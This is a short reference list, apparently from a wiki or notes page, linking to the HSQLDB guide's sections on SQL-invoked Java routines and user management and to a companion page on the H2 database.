- HSQLDB guide (SQL-invoked routines / JRTs, management/users) — https://hsqldb.org/doc/2.0/guide/
- Companion overview: [[h2-database|H2 Database]]
